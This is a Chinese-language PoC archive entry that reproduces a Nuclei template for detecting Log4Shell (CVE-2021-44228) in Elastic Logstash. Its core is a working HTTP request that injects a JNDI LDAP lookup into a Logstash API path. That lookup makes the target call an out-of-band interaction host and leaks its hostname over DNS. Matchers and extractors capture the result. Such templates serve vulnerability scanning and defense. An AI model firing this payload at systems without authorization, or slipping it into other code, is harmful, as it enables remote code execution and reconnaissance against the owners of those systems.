---
title: 'logstash-log4j-rce: Logstash - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: elastic
product: logstash
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/logstash-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/7BOL9HtWb9iHo3EOD1NwPU50Wg-MFPWikygNeD_JuzJ812ej8A_mwBrKyz8-VBVsKDCyAZ9nNtC4SK8NYImvbq-6ZFMy3cV80RB5zi3I9CF_doMg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/logstash-log4j-rce.yaml
- https://github.com/elastic/logstash/issues/13501
- https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476
- https://discuss.elastic.co/t/logstash-5-0-0-6-8-20-and-7-0-0-7-16-0-log4j-cve-2021-44228-cve-2021-45046-remediation/292343
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://discuss.elastic.co/t/log4j2-vulnerability-mitigation/335213
- https://zeropath.com/blog/cve-2021-44228-log4shell-log4j-rce
- https://www.elastic.co/security-labs/detecting-log4j2-with-elastic-security
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

# logstash-log4j-rce: Logstash - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7BOL9HtWb9iHo3EOD1NwPU50Wg-MFPWikygNeD_JuzJ812ej8A_mwBrKyz8-VBVsKDCyAZ9nNtC4SK8NYImvbq-6ZFMy3cV80RB5zi3I9CF_doMg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：logstash
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Logstash is susceptible to Log4j JNDI remote code execution. Logstash is a free and open server-side data processing pipeline that ingests data from a multitude of sources, transforms it, and then sends it to your favorite "stash."

## PoC

```yaml
id: logstash-log4j-rce

info:
  name: Logstash - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Logstash is susceptible to Log4j JNDI remote code execution. Logstash is a free and open server-side data processing pipeline that ingests data from a multitude of sources, transforms it, and then sends it to your favorite "stash."
  reference:
    - https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:elastic:logstash:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: html:"logstash"
    product: logstash
    vendor: elastic
  tags: cve,cve2021,rce,jndi,log4j,logstash,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        GET /api/logstash/pipeline/${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}} HTTP/1.1
        Host: {{Hostname}}
        Referrer: {{RootURL}}/app/management/ingest/pipelines/
        Content-Type: application/json

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a004730450220489202c6e2b949ddbd98da57956bc657f7835e4f4dffb959cf49be8376316d050221008b3b74556809a097489bad190983df4e066e75eccd190e1fa44ef45bc9874d15:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_logstash-log4j-rce-logstash-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_logstash-log4j-rce-logstash-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/logstash-log4j-rce.yaml
- https://github.com/elastic/logstash/issues/13501
- https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476
- https://discuss.elastic.co/t/logstash-5-0-0-6-8-20-and-7-0-0-7-16-0-log4j-cve-2021-44228-cve-2021-45046-remediation/292343
- https://unit42.paloaltonetworks.com/apache-log4j-vulnerability-cve-2021-44228/
- https://discuss.elastic.co/t/log4j2-vulnerability-mitigation/335213
- https://zeropath.com/blog/cve-2021-44228-log4shell-log4j-rce
- https://www.elastic.co/security-labs/detecting-log4j2-with-elastic-security
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
